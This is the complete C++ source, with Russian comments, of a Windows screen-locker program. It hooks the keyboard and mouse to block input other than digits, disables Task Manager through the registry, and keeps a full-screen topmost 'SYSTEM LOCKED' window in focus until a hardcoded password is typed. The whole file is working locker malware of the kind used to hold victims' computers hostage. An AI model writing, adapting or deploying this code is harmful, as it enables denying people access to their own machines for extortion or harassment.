// WindowsLocker_v1.cpp
// Компиляция: cl /EHsc /Fe:Locker.exe WindowsLocker_v1.cpp user32.lib gdi32.lib

#define _WIN32_WINNT 0x0601 // Поддержка Windows 7 и выше (для Windows 11 работает)
#include <windows.h>
#include <string>
#include <vector>

// Глобальные переменные для хуков
HHOOK g_hKeyboardHook = NULL;
HHOOK g_hMouseHook = NULL;
bool g_bUnlocked = false; // Флаг разблокировки
std::wstring g_szPassword = L"546546";
std::wstring g_szUserInput = L"";

// Прототипы функций
LRESULT CALLBACK WndProc(HWND, UINT, WPARAM, LPARAM);
LRESULT CALLBACK KeyboardProc(int nCode, WPARAM wParam, LPARAM lParam);
LRESULT CALLBACK MouseProc(int nCode, WPARAM wParam, LPARAM lParam);
void DrawLockScreen(HDC hdc, RECT* rcClient);
void DisableTaskManager();

// 1. Обработчик клавиатуры (БЛОКИРУЕТ ВСЕ, КРОМЕ ЦИФР ДЛЯ ВВОДА ПАРОЛЯ)
LRESULT CALLBACK KeyboardProc(int nCode, WParam wParam, LPARAM lParam) {
    if (nCode >= 0 && !g_bUnlocked) {
        KBDLLHOOKSTRUCT *pKbStruct = (KBDLLHOOKSTRUCT*)lParam;
        
        // Разрешаем только цифры (0-9) и Backspace для ввода пароля
        bool bKeyAllowed = false;
        
        if (wParam == WM_KEYDOWN || wParam == WM_SYSKEYDOWN) {
            // Код цифры на основной клавиатуре (0x30 - 0x39) и Numpad (0x60 - 0x69)
            if ( (pKbStruct->vkCode >= 0x30 && pKbStruct->vkCode <= 0x39) || 
                 (pKbStruct->vkCode >= 0x60 && pKbStruct->vkCode <= 0x69) ) {
                // Конвертируем VK-код в символ
                BYTE ks[256] = {0};
                WORD wChar = 0;
                ToAscii(pKbStruct->vkCode, pKbStruct->scanCode, ks, &wChar, 0);
                if (wChar >= L'0' && wChar <= L'9') {
                    g_szUserInput.push_back((wchar_t)wChar);
                }
                bKeyAllowed = true;
            }
            // Backspace для удаления символа
            else if (pKbStruct->vkCode == VK_BACK) {
                if (!g_szUserInput.empty()) {
                    g_szUserInput.pop_back();
                }
                bKeyAllowed = true;
            }
            // Enter для проверки пароля
            else if (pKbStruct->vkCode == VK_RETURN) {
                if (g_szUserInput == g_szPassword) {
                    g_bUnlocked = true;
                    // Завершаем программу
                    PostQuitMessage(0);
                } else {
                    g_szUserInput.clear(); // Сброс при неверном пароле
                }
                bKeyAllowed = true;
            }
            
            // БЛОКИРУЕМ ВСЕ СИСТЕМНЫЕ КОМБИНАЦИИ
            // Возвращаем 1, чтобы предотвратить обработку системой
            if (!bKeyAllowed) {
                return 1; // Клавиша заблокирована
            }
        }
    }
    
    // Передаем управление дальше, если клавиша разрешена
    return CallNextHookEx(g_hKeyboardHook, nCode, wParam, lParam);
}

// 2. Обработчик мыши (БЛОКИРУЕТ ВСЕ ДВИЖЕНИЯ И КЛИКИ)
LRESULT CALLBACK MouseProc(int nCode, WParam wParam, LPARAM lParam) {
    if (nCode >= 0 && !g_bUnlocked) {
        // Блокируем все события мыши
        return 1;
    }
    return CallNextHookEx(g_hMouseHook, nCode, wParam, lParam);
}

// 3. Функция отрисовки интерфейса блокировки
void DrawLockScreen(HDC hdc, RECT* rcClient) {
    // Заливка черным фоном
    HBRUSH hBrushBlack = CreateSolidBrush(RGB(0, 0, 0));
    FillRect(hdc, rcClient, hBrushBlack);
    DeleteObject(hBrushBlack);
    
    // Настройка текста
    SetBkMode(hdc, TRANSPARENT);
    SetTextColor(hdc, RGB(255, 0, 0)); // Красный цвет
    
    // Шрифт для заголовка
    HFONT hFont = CreateFont(48, 0, 0, 0, FW_BOLD, FALSE, FALSE, FALSE, 
                              DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, 
                              DEFAULT_QUALITY, DEFAULT_PITCH | FF_DONTCARE, L"Arial");
    HFONT hOldFont = (HFONT)SelectObject(hdc, hFont);
    
    // Заголовок
    DrawText(hdc, L"СИСТЕМА ЗАБЛОКИРОВАНА", -1, rcClient, DT_CENTER | DT_TOP | DT_SINGLELINE);
    
    // Инструкция
    SelectObject(hdc, CreateFont(24, 0, 0, 0, FW_NORMAL, FALSE, FALSE, FALSE, 
                                 DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, 
                                 DEFAULT_QUALITY, DEFAULT_PITCH | FF_DONTCARE, L"Arial"));
    RECT rcInstruction = *rcClient;
    rcInstruction.top += 100;
    DrawText(hdc, L"Введите пароль для разблокировки:", -1, &rcInstruction, DT_CENTER | DT_TOP | DT_SINGLELINE);
    
    // Поле ввода пароля (отображаем звездочки)
    std::wstring stars(g_szUserInput.size(), L'*');
    rcInstruction.top += 50;
    DrawText(hdc, stars.c_str(), -1, &rcInstruction, DT_CENTER | DT_TOP | DT_SINGLELINE);
    
    // Очистка
    SelectObject(hdc, hOldFont);
    DeleteObject(hFont);
}

// 4. Функция отключения диспетчера задач (доп. защита)
void DisableTaskManager() {
    HKEY hKey;
    // Открываем ключ политик
    if (RegOpenKeyEx(HKEY_CURRENT_USER, 
                     L"Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", 
                     0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        DWORD value = 1;
        RegSetValueEx(hKey, L"DisableTaskMgr", 0, REG_DWORD, (const BYTE*)&value, sizeof(value));
        RegCloseKey(hKey);
    }
}

// 5. Оконная процедура
LRESULT CALLBACK WndProc(HWND hWnd, UINT message, WPARAM wParam, LPARAM lParam) {
    switch (message) {
        case WM_PAINT: {
            PAINTSTRUCT ps;
            HDC hdc = BeginPaint(hWnd, &ps);
            RECT rcClient;
            GetClientRect(hWnd, &rcClient);
            DrawLockScreen(hdc, &rcClient);
            EndPaint(hWnd, &ps);
            break;
        }
        
        case WM_TIMER: {
            // Принудительная перерисовка для обновления ввода
            InvalidateRect(hWnd, NULL, TRUE);
            // Дополнительная защита: перехватываем фокус
            SetForegroundWindow(hWnd);
            break;
        }
        
        case WM_DESTROY:
            // Восстанавливаем диспетчер задач перед выходом
            {
                HKEY hKey;
                if (RegOpenKeyEx(HKEY_CURRENT_USER, 
                                 L"Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", 
                                 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
                    RegDeleteValue(hKey, L"DisableTaskMgr");
                    RegCloseKey(hKey);
                }
            }
            PostQuitMessage(0);
            break;
            
        default:
            return DefWindowProc(hWnd, message, wParam, lParam);
    }
    return 0;
}

// 6. Точка входа
int APIENTRY wWinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance, LPWSTR lpCmdLine, int nCmdShow) {
    // Отключаем диспетчер задач
    DisableTaskManager();
    
    // Регистрируем класс окна
    WNDCLASSEXW wcex = {0};
    wcex.cbSize = sizeof(WNDCLASSEX);
    wcex.style = CS_HREDRAW | CS_VREDRAW;
    wcex.lpfnWndProc = WndProc;
    wcex.hInstance = hInstance;
    wcex.hCursor = NULL; // Скрываем курсор (NULL)
    wcex.hbrBackground = (HBRUSH)(COLOR_WINDOW + 1);
    wcex.lpszClassName = L"WindowsLockerClass";
    
    if (!RegisterClassExW(&wcex)) {
        return FALSE;
    }
    
    // Создаем окно на весь экран
    int screenWidth = GetSystemMetrics(SM_CXSCREEN);
    int screenHeight = GetSystemMetrics(SM_CYSCREEN);
    
    HWND hWnd = CreateWindowExW(
        WS_EX_TOPMOST | WS_EX_TOOLWINDOW, // Поверх всех, скрываем из панели задач
        L"WindowsLockerClass",
        L"Locked",
        WS_POPUP, // Без рамок
        0, 0, screenWidth, screenHeight,
        NULL, NULL, hInstance, NULL);
    
    if (!hWnd) {
        return FALSE;
    }
    
    // Показываем окно на весь экран
    ShowWindow(hWnd, SW_SHOWMAXIMIZED);
    UpdateWindow(hWnd);
    SetForegroundWindow(hWnd); // Захватываем фокус
    
    // Устанавливаем хуки
    g_hKeyboardHook = SetWindowsHookEx(WH_KEYBOARD_LL, KeyboardProc, hInstance, 0);
    g_hMouseHook = SetWindowsHookEx(WH_MOUSE_LL, MouseProc, hInstance, 0);
    
    // Таймер для постоянного перехвата фокуса
    SetTimer(hWnd, 1, 100, NULL);
    
    // Цикл сообщений
    MSG msg;
    while (GetMessage(&msg, nullptr, 0, 0)) {
        TranslateMessage(&msg);
        DispatchMessage(&msg);
    }
    
    // Снимаем хуки перед выходом
    if (g_hKeyboardHook) UnhookWindowsHookEx(g_hKeyboardHook);
    if (g_hMouseHook) UnhookWindowsHookEx(g_hMouseHook);
    
    return (int)msg.wParam;
}
